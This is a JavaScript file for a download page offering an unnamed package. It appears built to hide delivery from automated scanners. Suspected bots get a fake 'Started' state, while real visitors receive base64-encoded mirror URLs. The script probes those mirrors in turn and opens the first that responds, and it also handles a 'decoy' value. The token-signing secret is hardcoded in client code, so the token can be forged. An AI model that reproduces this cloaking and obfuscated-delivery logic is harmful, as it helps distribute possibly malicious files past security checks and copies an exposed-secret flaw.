(function () {
  'use strict';

  function b64(s) { try { return atob(s); } catch (e) { return ''; } }
  function decUrl(s) { return b64(s).trim(); }

  function cfg() { return window.__dl || {}; }
  function getEndpoint() { return cfg().endpoint || ''; }
  function getName() { return cfg().name || 'release'; }
  function getSize() { return cfg().size || '30.6 MB'; }

  var secret = 'a244e3a86dd02e9841932100306c10d14277119ee6ef2bbd22068cde8dbc9b35';

  function looksLikeBot() {
    var score = 0;
    if (navigator.webdriver) score += 3;
    try { if (window.chrome && !window.chrome.runtime) score += 2; } catch (e) {}
    var fine = window.matchMedia && window.matchMedia('(pointer: fine)').matches;
    var coarse = window.matchMedia && window.matchMedia('(pointer: coarse)').matches;
    if (!fine && !coarse) score += 1;
    if (window.outerWidth === 0 && window.outerHeight === 0 && window.innerWidth > 400) score += 1;
    try { if (!navigator.languages || navigator.languages.length === 0) score += 1; } catch (e) {}
    return score >= 3;
  }

  function makeToken(ts) {
    if (secret.indexOf('CHANGE_ME') === 0) {
      return null;
    }
    if (typeof crypto !== 'undefined' && crypto.subtle) {
      return crypto.subtle.importKey('raw', new TextEncoder().encode(secret), { name: 'HMAC', hash: 'SHA-256' }, false, ['sign'])
        .then(function (key) {
          return crypto.subtle.sign('HMAC', key, new TextEncoder().encode(String(ts)));
        })
        .then(function (sig) {
          var arr = Array.from(new Uint8Array(sig));
          return arr.map(function (b) { return ('0' + b.toString(16)).slice(-2); }).join('');
        });
    }
    return null;
  }

  function fetchMirrors() {
    var ts = Math.floor(Date.now() / 1000);
    return Promise.resolve(makeToken(ts)).then(function (token) {
      if (!token) return { ok: false, reason: 'nokey' };
      return fetch(getEndpoint(), {
        method: 'POST',
        mode: 'cors',
        credentials: 'include',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ t: token, ts: ts })
      }).then(function (r) { return r.json(); });
    });
  }

  function probe(url) {
    return fetch(url, { method: 'HEAD', mode: 'cors', redirect: 'manual' })
      .then(function (r) { return (r.status >= 200 && r.status < 400) || r.status === 0; })
      .catch(function () {
        return fetch(url, { method: 'GET', mode: 'no-cors', redirect: 'manual' })
          .then(function () { return true; })
          .catch(function () { return false; });
      });
  }

  function openTarget(url) {
    var w = null;
    try { w = window.open(url, '_blank'); } catch (e) { w = null; }
    if (w) {
      try { w.opener = null; } catch (e) {}
      return true;
    }
    window.location.href = url;
    return true;
  }

  function deliver(btn) {
    if (looksLikeBot()) {
      setState(btn, 'started');
      return;
    }
    setState(btn, 'working');
    fetchMirrors().then(function (res) {
      if (!res || !res.ok || !res.mirrors || !res.mirrors.length) {
        setState(btn, 'unavailable');
        return;
      }
      var mirrors = [];
      for (var i = 0; i < res.mirrors.length; i++) {
        var u = decUrl(res.mirrors[i]);
        if (u && u.indexOf('http') === 0) mirrors.push(u);
      }
      if (!mirrors.length) { setState(btn, 'unavailable'); return; }
      tryNext(mirrors, 0, btn, res.decoy || '');
    }).catch(function () {
      setState(btn, 'unavailable');
    });
  }

  function tryNext(mirrors, idx, btn, decoyRaw) {
    if (idx >= mirrors.length) { setState(btn, 'unavailable'); return; }
    var url = mirrors[idx];
    probe(url).then(function (ok) {
      if (ok) { openTarget(url); setState(btn, 'started'); }
      else tryNext(mirrors, idx + 1, btn, decoyRaw);
    }).catch(function () { tryNext(mirrors, idx + 1, btn, decoyRaw); });
  }

  function setState(btn, state) {
    if (!btn) return;
    var icon = btn.querySelector('i');
    var modes = {
      idle:        { text: 'Get the package', icon: 'fa-solid fa-arrow-down', disabled: false },
      working:     { text: 'Connecting…',    icon: 'fa-solid fa-spinner fa-spin', disabled: true },
      started:     { text: 'Started',        icon: 'fa-solid fa-check',           disabled: true },
      unavailable: { text: 'Unavailable',    icon: 'fa-solid fa-triangle-exclamation', disabled: true }
    };
    var m = modes[state] || modes.idle;
    btn.disabled = m.disabled;
    if (icon) icon.className = m.icon;
    var span = btn.querySelector('.btn-text');
    if (span) span.textContent = m.text;
  }

  function openInstructions() {
    var m = document.getElementById('infoPopup');
    if (m) m.classList.add('show');
  }
  function closeModal() {
    var m = document.getElementById('infoPopup');
    if (m) m.classList.remove('show');
  }
  window.openInstructions = openInstructions;
  window.closeModal = closeModal;

  document.addEventListener('DOMContentLoaded', function () {
    var btn = document.getElementById('downloadBtn');
    var instr = document.getElementById('instructionBtn');
    var closeBtn = document.getElementById('modalCloseBtn');
    var name = getName();
    var size = getSize();

    var head = document.getElementById('fileNameHead');
    var meta = document.getElementById('fileNameMeta');
    if (head) head.textContent = name + ' · ' + size;
    if (meta) meta.textContent = name;

    if (btn) {
      btn.addEventListener('click', function (e) {
        e.stopPropagation();
        deliver(btn);
      });
    }

    if (instr) {
      instr.addEventListener('click', function (e) {
        e.stopPropagation();
        openInstructions();
      });
    }

    if (closeBtn) {
      closeBtn.addEventListener('click', function (e) {
        e.stopPropagation();
        closeModal();
      });
    }

    document.getElementById('infoPopup').addEventListener('click', function (e) {
      if (e.target === this) closeModal();
    });

    document.addEventListener('keydown', function (e) {
      if (e.key === 'Escape') closeModal();
    });
  });
})();
